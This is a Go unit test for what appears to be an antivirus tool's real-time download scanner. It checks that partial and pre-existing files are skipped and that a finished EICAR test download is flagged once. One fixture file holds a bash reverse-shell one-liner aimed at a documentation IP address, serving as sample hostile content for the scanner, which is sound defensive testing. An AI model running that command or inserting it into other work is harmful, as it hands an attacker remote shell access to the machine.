package guard

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/hernalfelix/mamochi/internal/state"
)

func TestRealtimeCatchesFinishedDownload(t *testing.T) {
	home := t.TempDir()
	g, err := Open(state.Dir(filepath.Join(home, "state")))
	if err != nil {
		t.Fatal(err)
	}
	dl := filepath.Join(home, "Downloads")
	_ = os.MkdirAll(dl, 0o755)
	old := filepath.Join(dl, "old.txt")
	_ = os.WriteFile(old, []byte("bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"), 0o644)
	rt := &Realtime{Dirs: []string{dl}, g: g, seen: map[string]rtFile{}}
	now := time.Now()
	if fs := rt.Poll(now); fs != nil {
		t.Fatal("files already present are not reported by real-time protection")
	}
	// A download in progress is ignored until it is renamed to its final name.
	part := filepath.Join(dl, "eicar.com.crdownload")
	eicar := `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`
	_ = os.WriteFile(part, []byte(eicar), 0o644)
	if fs := rt.Poll(now.Add(time.Second)); fs != nil {
		t.Fatal("partial downloads must be skipped")
	}
	_ = os.Rename(part, filepath.Join(dl, "eicar.com"))
	if fs := rt.Poll(now.Add(2 * time.Second)); fs != nil {
		t.Fatal("wait until the size is stable")
	}
	fs := rt.Poll(now.Add(4 * time.Second))
	if len(fs) != 1 || fs[0].Path != filepath.Join(dl, "eicar.com") {
		t.Fatalf("expected the finished download to be caught, got %+v", fs)
	}
	if _, err := g.Find(fs[0].ID); err != nil {
		t.Fatalf("finding must be actionable: %v", err)
	}
	if fs := rt.Poll(now.Add(6 * time.Second)); fs != nil {
		t.Fatal("a file is reported once")
	}
}
